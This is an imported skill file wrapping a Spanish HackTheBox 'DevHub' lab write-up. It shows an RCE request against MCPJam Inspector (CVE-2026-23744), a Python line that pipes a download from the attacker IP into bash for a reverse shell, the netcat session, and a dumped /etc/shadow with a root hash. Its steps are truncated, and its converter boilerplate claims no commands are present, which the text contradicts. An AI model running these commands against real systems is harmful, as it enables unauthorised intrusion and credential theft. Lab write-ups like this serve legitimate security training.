---
id: challenge-hackthebox-devhub-sckull-blog-c9bad3
name: HackTheBox - DevHub - sckull - Blog
description: > Source: https://sckull.github.io/posts/devhub/ # HackTheBox - DevHub [sckull](https://sckull.github.io/about/) · October 10, 2026 · 3 min read ·
category: web
triggers: [hackthebox - devhub - sckull - blog, web, hackthebox, devhub, sckull, blog]
tools: [curl]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: url-writeups2-2026-12-03-4284a8d5c580
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# HackTheBox - DevHub - sckull - Blog

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `url-writeups2-2026-12-03-4284a8d5c580.json` (`TECH-F7263E804B02AEA5`)
**Source validation:** `imported`

## When to use

- HackTheBox - DevHub - sckull - Blog
- web

## Steps

### 1. Informacion de la Maquina

DevHub expone MCPJam Inspector con un RCE que permitio el acceso inicial. En los procesos de la maquina se identifico el token de acceso para Jupyter Notebook y una API, accedimos a estos localmente tras ejecutar Reverse Port Forwarding. Jupyter permitio ejecutar comandos y acceder a un nuevo usuario. Finalmente logramos acceso root, tras identificar un token para la API y analizar el codigo fuente de esta, lo que permitio obtener una clave privada para root. [DevHub](https://app.hackthebox.com/machines/903) DificultadMEDIO OSLinux Fecha de Salida2026-05-30 Maker[Neetrox](https://app.hackthebox.com/users/1949055) First User Blood[xtk](https://app.hackthebox.com/users/480556) (0H 6M 21S) Firs

**Expected:** Section objective confirmed; continue to the next documented step.

### 2. Recon

### nmap `nmap` muestra multiples puertos abiertos: http (80), 6274 (http) y ssh (22). bash 1# Nmap 7.99 scan initiated Thu Jun 4 21:05:29 2026 as: /usr/lib/nmap/nmap --privileged -p22,80,6274 -sV -sC -oN nmap_scan 10.129.9.253 2Nmap scan report for 10.129.9.253 3Host is up (0.26s latency). 4 5PORT STATE SERVICE VERSION 622/tcp open ssh OpenSSH 8.9p1 Ubuntu 3ubuntu0.15 (Ubuntu Linux; protocol 2.0) 7| ssh-hostkey: 8| 256 35:78:2e:79:0d:87:13:05:2f:53:8e:e7:3c:55:b6:4c (ECDSA) 9|_ 256 dd:56:8e:bc:da:b8:38:3e:9a:cd:0b:74:ee:53:85:f8 (ED25519) 1080/tcp open http nginx 1.18.0 (Ubuntu) 11|_http-title: Did not follow redirect to http://devhub.htb/ 12|_http-server-header: nginx/1.18.0 (Ubuntu) 13627

**Expected:** Section objective confirmed; continue to the next documented step.

### 3. User - mcp-dev via CVE-2026-23744

Modificamos el [PoC](https://github.com/MCPJam/inspector/security/advisories/GHSA-232v-j27c-5pp6) indicando un `ping` a nuestra maquina. bash 1curl http://devhub.htb:6274/api/mcp/connect --header "Content-Type: application/json" --data '{"serverConfig":{"command":"/bin/bash","args":["-c", "ping -c 3 10.10.15.152"],"env":{}},"serverId":"mcp-server-01"}' La ejecucion muestra un error. bash 1 curl http://devhub.htb:6274/api/mcp/connect --header "Content-Type: application/json" --data '{"serverConfig":{"command":"/bin/bash","args":["-c", "ping -c 3 10.10.15.152"],"env":{}},"serverId":"mcp-server-01"}' 2{"success":false,"error":"Connection failed for server mcp-server-01: MCP error -32000: Connec

**Expected:** Section objective confirmed; continue to the next documented step.

### 4. User - Analyst

Realizamos la ejecucion de una shell inversa para este usuario en la hoja de jupyter. python 1import os 2os.system('curl -s 10.10.15.152:8000/10.10.15.152:1336|bash') Logrando el acceso a este usuario y a la flag `user.txt`. bash 1❯ rlwrap nc -lvp 1336 2listening on [any] 1336 ... 3connect to [10.10.15.152] from devhub.htb [10.129.9.253] 45554 4/bin/sh: 0: can't access tty; job control turned off 5$ whoami;id;pwd 6analyst 7uid=1002(analyst) gid=1002(analyst) groups=1002(analyst) 8/home/analyst/notebooks 9$ ls 10quarterly_analysis.ipynb 11$ cd 12$ ls 13jupyter-env 14notebooks 15user.txt 16$ cat user.txt 178720f825152ad147d957f098379fb720 18$

**Expected:** Section objective confirmed; continue to the next documented step.

### 5. Privesc

El archivo `.opsmcp_key` muestra la API Key para el puerto 5000. bash 1$ ls -lah 2total 60K 3drwxr-x--- 10 analyst analyst 4.0K Jun 5 02:08 . 4drwxr-xr-x 4 root root 4.0K Mar 16 21:25 .. 5-rw------- 1 analyst analyst 0 May 27 12:22 .bash_history 6-rw-r--r-- 1 analyst analyst 220 Jan 6 2022 .bash_logout 7-rw-r--r-- 1 analyst analyst 3.7K Jan 6 2022 .bashrc 8drwx------ 2 analyst analyst 4.0K Jan 22 16:05 .cache 9drwxr-xr-x 3 analyst analyst 4.0K May 26 08:42 .ipython 10drwxr-xr-x 3 analyst analyst 4.0K Jun 5 02:03 .jupyter 11drwxr-xr-x 7 analyst analyst 4.0K Jan 22 15:06 jupyter-env 12lrwxrwxrwx 1 root root 9 Jan 23 15:37 .lesshst -> /dev/null 13drwxr-xr-x 3 analyst analyst 4.0K Jan 22 15:08 .

**Expected:** Section objective confirmed; continue to the next documented step.

### 6. Loot

### Dump Hashes Realizamos la lectura del archivo `/etc/shadow`. bash 1root@devhub:~# cat /etc/shadow 2root:$y$j9T$hs9aMjzQ1n23T0GaQg/jy/$YhFD.ZpVLKwc0h3IQZsM.NTiqamcbmtK0ZzLDcaVsmD:20599:0:99999:7::: 3daemon:*:19977:0:99999:7::: 4bin:*:19977:0:99999:7::: 5sys:*:19977:0:99999:7::: 6sync:*:19977:0:99999:7::: 7games:*:19977:0:99999:7::: 8man:*:19977:0:99999:7::: 9lp:*:19977:0:99999:7::: 10mail:*:19977:0:99999:7::: 11news:*:19977:0:99999:7::: 12uucp:*:19977:0:99999:7::: 13proxy:*:19977:0:99999:7::: 14www-data:*:19977:0:99999:7::: 15backup:*:19977:0:99999:7::: 16list:*:19977:0:99999:7::: 17irc:*:19977:0:99999:7::: 18gnats:*:19977:0:99999:7::: 19nobody:*:19977:0:99999:7::: 20_apt:*:19977:0:99999:

**Expected:** Section objective confirmed; continue to the next documented step.

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
